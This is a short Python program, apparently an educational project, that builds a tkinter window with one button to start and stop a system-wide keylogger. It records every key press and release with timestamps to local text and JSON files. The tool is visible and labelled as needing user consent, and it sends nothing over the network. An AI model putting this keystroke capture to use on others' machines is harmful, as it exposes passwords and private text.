import tkinter as tk
from pynput import keyboard
import json
from datetime import datetime
import threading

# ---------------- GLOBAL VARIABLES ----------------
listener = None
logging_active = False
key_logs = []

# ---------------- FILE FUNCTIONS ----------------
def save_txt(event, key):
    with open("logs.txt", "a") as f:
        time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        f.write(f"{time} - {event} - {key}\n")

def save_json():
    with open("logs.json", "w") as f:
        json.dump(key_logs, f, indent=4)

# ---------------- KEYBOARD EVENTS ----------------
def on_press(key):
    if logging_active:
        data = {
            "event": "Pressed",
            "key": str(key),
            "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        key_logs.append(data)
        save_txt("Pressed", key)
        save_json()

def on_release(key):
    if logging_active:
        data = {
            "event": "Released",
            "key": str(key),
            "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        key_logs.append(data)
        save_txt("Released", key)
        save_json()

# ---------------- START / STOP ----------------
def start_logging():
    global listener, logging_active
    logging_active = True
    status_label.config(text="Status: Logging Started", fg="green")

    listener = keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    )
    listener.start()

def stop_logging():
    global listener, logging_active
    logging_active = False
    status_label.config(text="Status: Logging Stopped", fg="red")

    if listener:
        listener.stop()

def toggle_logging():
    if not logging_active:
        start_logging()
        toggle_btn.config(text="STOP LOGGING", bg="#e74c3c")
    else:
        stop_logging()
        toggle_btn.config(text="START LOGGING", bg="#2ecc71")

# ---------------- GUI ----------------
root = tk.Tk()
root.title("One Button Keylogger")
root.geometry("420x260")
root.resizable(False, False)
root.configure(bg="#f4f6f7")

title = tk.Label(
    root,
    text="One-Button Keyboard Logger",
    font=("Arial", 16, "bold"),
    bg="#f4f6f7"
)
title.pack(pady=15)

status_label = tk.Label(
    root,
    text="Status: Logging Stopped",
    font=("Arial", 12),
    fg="red",
    bg="#f4f6f7"
)
status_label.pack(pady=10)

toggle_btn = tk.Button(
    root,
    text="START LOGGING",
    font=("Arial", 14, "bold"),
    bg="#2ecc71",
    fg="white",
    width=18,
    height=2,
    command=toggle_logging
)
toggle_btn.pack(pady=20)

note = tk.Label(
    root,
    text="Educational Project | User Consent Required",
    font=("Arial", 9),
    bg="#f4f6f7"
)
note.pack(side="bottom", pady=10)

root.mainloop()
